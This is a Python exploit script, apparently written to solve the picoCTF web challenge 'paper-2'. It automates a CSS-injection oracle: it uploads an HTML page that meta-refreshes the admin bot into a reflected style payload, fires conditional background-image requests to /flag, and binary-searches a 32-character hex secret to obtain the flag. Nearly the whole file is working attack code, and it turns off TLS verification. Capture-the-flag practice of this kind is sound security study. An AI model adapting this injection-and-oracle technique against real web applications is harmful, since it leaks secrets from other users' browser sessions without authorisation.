#!/usr/bin/env python3
"""
paper-2 - CSS Oracle Binary Search Exploit
picoCTF Web - Hard (500 pts)

Vulnerability:
  Reflected XSS in /secret (payload parameter) with CSP that blocks scripts
  but allows inline styles. CSS attribute selectors (body[secret^="..."]) 
  conditionally fire background-image requests to /flag.
  
  /flag uses redis.getdel() which atomically deletes the secret.
  We poll /flag after each visit:
    "nice try" → bot consumed it → CSS condition matched → prefix is correct
    "wrong"    → we consumed it → condition did NOT match

Binary Search:
  CSS supports comma-separated selectors to test groups of hex chars.
  Each visit tests if the secret starts with known_prefix + ANY of the test chars.
  Narrow down with binary search across 16 hex chars.
  32 positions × ~4 tests each × ~65s per visit ≈ 2.3 hours worst case
"""

import requests
import time
import urllib.parse
import sys

BASE = "https://lonely-island.picoctf.net:61067"
HEX = "0123456789abcdef"
POLL_DELAY = 15  # seconds before checking /flag after triggering visit

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def api_get(path):
    s = requests.Session()
    try:
        r = s.get(f"{BASE}{path}", verify=False, timeout=30)
        return r
    except Exception as e:
        log(f"  GET {path}: {e}")
    return None


def upload(content, ct="text/html"):
    s = requests.Session()
    try:
        r = s.post(f"{BASE}/upload", files={"file": ("f", content, ct)},
                   verify=False, allow_redirects=False, timeout=30)
        loc = r.headers.get("Location", "")
        if loc:
            return loc.split("/")[-1]
    except Exception as e:
        log(f"  Upload: {e}")
    return None


def trigger_visit(fid):
    """Wait for bot to be free, then trigger visit."""
    for _ in range(120):
        try:
            s = requests.Session()
            r = s.get(f"{BASE}/visit/{fid}", verify=False, timeout=15)
            text = r.text.strip()
            if "visiting" in text:
                return True
            if "not found" in text:
                return False
            # Bot busy, wait
            time.sleep(1)
        except:
            time.sleep(1)
    return False


def test_prefix(prefix):
    """
    CSS: body[secret^="<prefix>"] { background: url(/flag?secret=x); }
    
    After the visit, checks /flag:
      "nice try" → secret was consumed by CSS match → prefix is correct
      "wrong"    → secret still exists → prefix is wrong
    Returns True (match), False (no match), or str (flag if we got lucky).
    """
    css = f"<style>body[secret^=\"{prefix}\"]{{background:url(/flag?secret=x);}}</style>"
    encoded = urllib.parse.quote(css)
    refresh_url = f"/secret?payload={encoded}"
    
    html = f"""<html><head>
<meta http-equiv="refresh" content="0;url={refresh_url}">
</head><body>x</body></html>"""
    
    fid = upload(html)
    if not fid:
        return None
    
    if not trigger_visit(fid):
        return None
    
    time.sleep(POLL_DELAY)
    
    r = api_get("/flag?secret=x")
    if not r:
        return None
    
    text = r.text.strip()
    if "picoCTF" in text and "wrong" not in text and "nice try" not in text:
        return text  # flag!
    if text == "nice try":
        return True
    if text == "wrong":
        return False
    return None


def test_group(prefix, chars):
    """
    Test if secret starts with prefix + ANY of the given chars.
    Uses comma-separated CSS selectors for batch testing.
    Returns True (match in group), False (no match), str (flag), None (error).
    """
    selectors = ", ".join(f'body[secret^="{prefix}{c}"]' for c in chars)
    css = f"<style>{selectors}{{background:url(/flag?secret=x);}}</style>"
    encoded = urllib.parse.quote(css)
    refresh_url = f"/secret?payload={encoded}"
    
    html = f"""<html><head>
<meta http-equiv="refresh" content="0;url={refresh_url}">
</head><body>x</body></html>"""
    
    fid = upload(html)
    if not fid:
        return None
    
    if not trigger_visit(fid):
        return None
    
    time.sleep(POLL_DELAY)
    
    r = api_get("/flag?secret=x")
    if not r:
        return None
    
    text = r.text.strip()
    if "picoCTF" in text and "wrong" not in text and "nice try" not in text:
        return text  # flag!
    if text == "nice try":
        return True  # group matched → correct char is in this group
    if text == "wrong":
        return False  # group didn't match → correct char is NOT in this group
    return None


def binary_search_char(known):
    """
    Binary search to find the next hex character of the secret.
    Uses the known prefix and tests groups of characters.
    Returns the character found, str (flag), or None.
    """
    candidates = list(HEX)
    
    while len(candidates) > 1:
        mid = len(candidates) // 2
        left = candidates[:mid]
        
        log(f"  Testing: '{known}' + {''.join(left)} ({len(left)} chars)")
        
        r = test_group(known, left)
        if r is True:
            # Character is in left group
            candidates = left
            log(f"  => Found in LEFT half: {''.join(left)}")
        elif r is False:
            # Character is in right group
            candidates = candidates[mid:]
            log(f"  => Found in RIGHT half: {''.join(candidates)}")
        elif isinstance(r, str):
            return r  # flag
        else:
            log(f"  => Test failed, retrying...")
            time.sleep(2)
            continue
    
    return candidates[0] if candidates else None


def main():
    log(f"=" * 60)
    log(f"paper-2 CSS Oracle Exploit")
    log(f"Target: {BASE}")
    log(f"=" * 60)
    
    # Check server
    r = api_get("/")
    if not r:
        log("Server unreachable!")
        return
    log(f"Server: {r.status_code}")
    
    r = api_get("/secret")
    log(f"Default secret: {r.text[:40] if r else 'FAIL'}...")
    
    known = ""
    for pos in range(32):
        log(f"\n{'='*60}")
        log(f"Position {pos:2d}/31 | Known: '{known}'")
        
        char = binary_search_char(known)
        
        if char is None:
            log(f"FAILED at position {pos}")
            break
        elif isinstance(char, str) and "picoCTF" in char:
            log(f"\n{'='*60}")
            log(f"FLAG FOUND: {char}")
            log(f"{'='*60}")
            return
        elif isinstance(char, str) and len(char) == 1:
            known += char
            log(f"Found: '{known}'")
        
        time.sleep(2)  # Brief pause between visits
    
    log(f"\nRecovered secret: {known}")
    
    if len(known) == 32:
        log(f"Calling /flag with recovered secret...")
        r = api_get(f"/flag?secret={known}")
        if r:
            log(f"Response: {r.text}")
            if "picoCTF" in r.text:
                log(f"\n{'='*60}")
                log(f"FLAG: {r.text.strip()}")
                log(f"{'='*60}")


if __name__ == "__main__":
    main()
